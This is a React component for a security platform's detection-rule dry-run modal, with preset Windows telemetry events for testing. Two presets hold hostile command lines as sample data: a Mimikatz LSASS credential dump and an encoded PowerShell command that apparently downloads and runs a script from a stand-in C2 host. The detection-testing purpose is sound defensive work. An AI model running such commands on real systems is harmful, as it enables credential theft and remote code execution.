import React, { useState } from 'react';
import { motion } from 'motion/react';
import {
  X,
  Play,
  CheckCircle2,
  XCircle,
  ShieldCheck,
  FileCode,
  Zap,
} from 'lucide-react';
import { useAuth } from '../../context/AuthContext';
import { useToast } from '../toast/ToastContext';
import { testDetectionRule } from '../../services/api';
import { IDetectionRule, IRuleTestResult } from '../../types/detection';
import { modalBackdropVariants, modalDialogVariants, useReducedMotionPreference, getAccessibleVariants } from '../../lib/motion';

interface RuleTestModalProps {
  rule: IDetectionRule | null;
  isOpen: boolean;
  onClose: () => void;
}

const PRESET_EVENTS = [
  {
    name: 'Mimikatz LSASS Dump',
    event: {
      '@timestamp': new Date().toISOString(),
      event: { code: '4688', action: 'process_creation', category: 'process', severity: 90 },
      host: { hostname: 'WIN-SRV-DC01', ip: '10.0.1.10', os: 'Windows Server 2022' },
      user: { name: 'SYSTEM', domain: 'CORP' },
      process: {
        name: 'mimikatz.exe',
        path: 'C:\\Temp\\mimikatz.exe',
        command_line: 'mimikatz.exe privilege::debug sekurlsa::logonpasswords exit',
        pid: 4892,
        parent_name: 'cmd.exe',
        hash_sha256: 'a1b2c3d4e5f67890abcdef1234567890abcdef1234567890abcdef1234567890',
      },
    },
  },
  {
    name: 'Encoded PowerShell Command',
    event: {
      '@timestamp': new Date().toISOString(),
      event: { code: '4688', action: 'process_creation', category: 'process', severity: 80 },
      host: { hostname: 'SECENG-WS01', ip: '10.0.4.42', os: 'Windows 11' },
      user: { name: 'secops-lead', domain: 'CORP' },
      process: {
        name: 'powershell.exe',
        path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
        command_line: 'powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AYwAyAC4AbABvAGMAYQBsAC8AcAAuAHAAcwAxACcAKQA=',
        pid: 8404,
        parent_name: 'explorer.exe',
      },
    },
  },
  {
    name: 'Failed Logon Event',
    event: {
      '@timestamp': new Date().toISOString(),
      event: { code: '4625', action: 'logon_failed', category: 'authentication', severity: 40 },
      host: { hostname: 'WIN-SRV-DC01', ip: '10.0.1.10', os: 'Windows Server 2022' },
      user: { name: 'administrator', domain: 'CORP' },
      network: { source_ip: '192.168.1.150', protocol: 'RDP', destination_port: 3389 },
    },
  },
  {
    name: 'Benign Clean Event',
    event: {
      '@timestamp': new Date().toISOString(),
      event: { code: '4688', action: 'process_creation', category: 'process', severity: 10 },
      host: { hostname: 'SECENG-WS01', ip: '10.0.4.42', os: 'Windows 11' },
      user: { name: 'alice', domain: 'CORP' },
      process: {
        name: 'notepad.exe',
        path: 'C:\\Windows\\System32\\notepad.exe',
        command_line: 'notepad.exe notes.txt',
        pid: 1204,
        parent_name: 'explorer.exe',
      },
    },
  },
];

export const RuleTestModal: React.FC<RuleTestModalProps> = ({
  rule,
  isOpen,
  onClose,
}) => {
  const { authFetch } = useAuth();
  const { toast } = useToast();
  const isReduced = useReducedMotionPreference();

  const [sampleEventJson, setSampleEventJson] = useState<string>(
    JSON.stringify(PRESET_EVENTS[0].event, null, 2)
  );
  const [isExecuting, setIsExecuting] = useState(false);
  const [testResult, setTestResult] = useState<IRuleTestResult | null>(null);

  if (!isOpen || !rule) return null;

  const handleSelectPreset = (presetIndex: number) => {
    setSampleEventJson(JSON.stringify(PRESET_EVENTS[presetIndex].event, null, 2));
    setTestResult(null);
  };

  const handleRunTest = async () => {
    let parsedEvent: Record<string, any>;
    try {
      parsedEvent = JSON.parse(sampleEventJson);
    } catch (err: any) {
      toast.error(`Sample event is not valid JSON: ${err.message}`, 'JSON Parse Error');
      return;
    }

    setIsExecuting(true);
    setTestResult(null);

    try {
      const result = await testDetectionRule(authFetch, {
        rule: {
          rule_id: rule.rule_id,
          name: rule.name,
          rule_type: rule.rule_type,
          detection_logic: rule.detection_logic,
        },
        sample_event: parsedEvent,
      });
      setTestResult(result);
    } catch (err: any) {
      toast.error(err.message || 'Failed to execute dry-run test', 'Test Failed');
    } finally {
      setIsExecuting(false);
    }
  };

  return (
    <motion.div
      variants={getAccessibleVariants(modalBackdropVariants, isReduced)}
      initial="initial"
      animate="animate"
      exit="exit"
      onClick={onClose}
      className="fixed inset-0 z-50 overflow-y-auto bg-black/75 flex items-center justify-center p-4"
    >
      <motion.div
        variants={getAccessibleVariants(modalDialogVariants, isReduced)}
        initial="initial"
        animate="animate"
        exit="exit"
        onClick={(e) => e.stopPropagation()}
        className="w-full max-w-3xl bg-card border border-border rounded-2xl shadow-2xl flex flex-col max-h-[90vh] overflow-hidden text-foreground"
      >
        {/* Header */}
        <div className="p-6 border-b border-border bg-muted/40 flex items-center justify-between">
          <div className="flex items-center space-x-3">
            <div className="p-2.5 rounded-xl bg-emerald-500/10 text-emerald-500 border border-emerald-500/20">
              <Zap className="w-5 h-5" />
            </div>
            <div>
              <h2 className="text-lg font-bold text-foreground tracking-tight">
                Dry-Run Rule Testing Sandbox
              </h2>
              <p className="text-xs text-muted-foreground">
                Evaluating <span className="text-primary font-mono font-medium">{rule.name}</span> ({rule.rule_id})
              </p>
            </div>
          </div>
          <button
            onClick={onClose}
            className="p-1.5 min-w-[32px] min-h-[32px] inline-flex items-center justify-center text-muted-foreground hover:text-foreground rounded-lg hover:bg-muted active:scale-[0.94] transition-all cursor-pointer focus:outline-none focus-visible:ring-2 focus-visible:ring-primary"
            aria-label="Close modal"
          >
            <X className="w-5 h-5 shrink-0" />
          </button>
        </div>

        {/* Zero Side Effects Notice */}
        <div className="px-6 py-2.5 bg-emerald-500/10 dark:bg-emerald-950/30 border-b border-emerald-500/20 text-emerald-600 dark:text-emerald-400 text-xs flex items-center space-x-2">
          <ShieldCheck className="w-4 h-4 shrink-0" />
          <span>
            <strong>Isolated Sandbox:</strong> Dry-run tests are evaluated in-memory. No alerts, database records, or notification dispatches will be triggered.
          </span>
        </div>

        {/* Content Body */}
        <div className="flex-1 overflow-y-auto p-6 space-y-6">
          {/* Preset Buttons */}
          <div>
            <span className="text-xs font-semibold text-muted-foreground uppercase tracking-wider block mb-2">
              Load Preset CES Telemetry
            </span>
            <div className="flex flex-wrap gap-2">
              {PRESET_EVENTS.map((preset, idx) => (
                <button
                  key={idx}
                  type="button"
                  onClick={() => handleSelectPreset(idx)}
                  className="px-3 py-1.5 rounded-lg border border-border bg-card hover:bg-muted text-xs text-foreground font-semibold inline-flex items-center justify-center whitespace-nowrap select-none leading-none active:scale-[0.975] transition-all shadow-sm cursor-pointer focus:outline-none focus-visible:ring-2 focus-visible:ring-primary"
                >
                  {preset.name}
                </button>
              ))}
            </div>
          </div>

          {/* Sample Event JSON input */}
          <div>
            <div className="flex items-center justify-between mb-2">
              <label className="text-xs font-semibold text-muted-foreground uppercase tracking-wider flex items-center space-x-1.5">
                <FileCode className="w-4 h-4 text-primary" />
                <span>Sample Normalized CES Event</span>
              </label>
              <span className="text-[11px] text-muted-foreground">Edit or paste custom event JSON</span>
            </div>
            <textarea
              value={sampleEventJson}
              onChange={(e) => setSampleEventJson(e.target.value)}
              rows={8}
              className="w-full px-3 py-2 rounded-xl bg-muted/40 border border-border text-primary font-mono text-xs focus:border-foreground/50 focus:outline-none"
            />
          </div>

          {/* Result Panel */}
          {testResult && (
            <div
              className={`p-5 rounded-xl border ${
                testResult.matched
                  ? 'bg-emerald-500/10 dark:bg-emerald-950/20 border-emerald-500/40 text-emerald-600 dark:text-emerald-300'
                  : 'bg-muted/30 border-border text-muted-foreground'
              } space-y-3 animate-fadeIn`}
            >
              <div className="flex items-center justify-between">
                <div className="flex items-center space-x-2.5">
                  {testResult.matched ? (
                    <CheckCircle2 className="w-6 h-6 text-emerald-500 shrink-0" />
                  ) : (
                    <XCircle className="w-6 h-6 text-muted-foreground shrink-0" />
                  )}
                  <div>
                    <h3 className="text-sm font-bold text-foreground">
                      {testResult.matched ? 'MATCH TRIGGERED' : 'NO MATCH'}
                    </h3>
                    <p className="text-xs text-muted-foreground">
                      {testResult.reason || (testResult.matched ? 'All rule conditions satisfied' : 'Event did not satisfy rule query criteria')}
                    </p>
                  </div>
                </div>

                <div className="text-right">
                  <span className="text-[11px] text-muted-foreground block">Execution Latency</span>
                  <span className="text-xs font-mono font-bold text-primary">
                    {testResult.execution_time_ms ? `${testResult.execution_time_ms.toFixed(2)} ms` : '< 1 ms'}
                  </span>
                </div>
              </div>

              {testResult.matched_conditions && testResult.matched_conditions.length > 0 && (
                <div className="pt-2 border-t border-emerald-500/20 text-xs">
                  <span className="font-semibold text-emerald-600 dark:text-emerald-400 block mb-1">Satisfied Conditions:</span>
                  <ul className="list-disc list-inside space-y-0.5 text-foreground">
                    {testResult.matched_conditions.map((cond, i) => (
                      <li key={i} className="font-mono text-[11px]">{cond}</li>
                    ))}
                  </ul>
                </div>
              )}
            </div>
          )}
        </div>

        {/* Footer Actions */}
        <div className="p-6 border-t border-border bg-muted/40 flex items-center justify-between">
          <span className="text-xs text-muted-foreground">
            Rule engine evaluates nested conditions & regex bounds safely.
          </span>
          <div className="flex items-center space-x-3">
            <motion.button
              whileHover={isReduced ? {} : { scale: 1.015 }}
              whileTap={isReduced ? {} : { scale: 0.975 }}
              type="button"
              onClick={onClose}
              className="px-4 py-2 rounded-lg border border-border bg-card hover:bg-muted text-foreground text-xs font-semibold inline-flex items-center justify-center whitespace-nowrap select-none leading-none transition-all cursor-pointer focus:outline-none focus-visible:ring-2 focus-visible:ring-primary"
            >
              Close
            </motion.button>
            <motion.button
              whileHover={isReduced ? {} : { scale: 1.015 }}
              whileTap={isReduced ? {} : { scale: 0.975 }}
              type="button"
              onClick={handleRunTest}
              disabled={isExecuting}
              className="inline-flex items-center justify-center space-x-2 px-5 py-2 rounded-lg bg-emerald-500 hover:bg-emerald-600 text-white dark:text-black text-xs font-bold whitespace-nowrap select-none leading-none transition-all shadow-sm disabled:opacity-50 cursor-pointer focus:outline-none focus-visible:ring-2 focus-visible:ring-emerald-500"
            >
              <Play className="w-4 h-4 fill-current shrink-0" />
              <span>{isExecuting ? 'Evaluating...' : 'Run Dry-Run Test'}</span>
            </motion.button>
          </div>
        </div>
      </motion.div>
    </motion.div>
  );
};
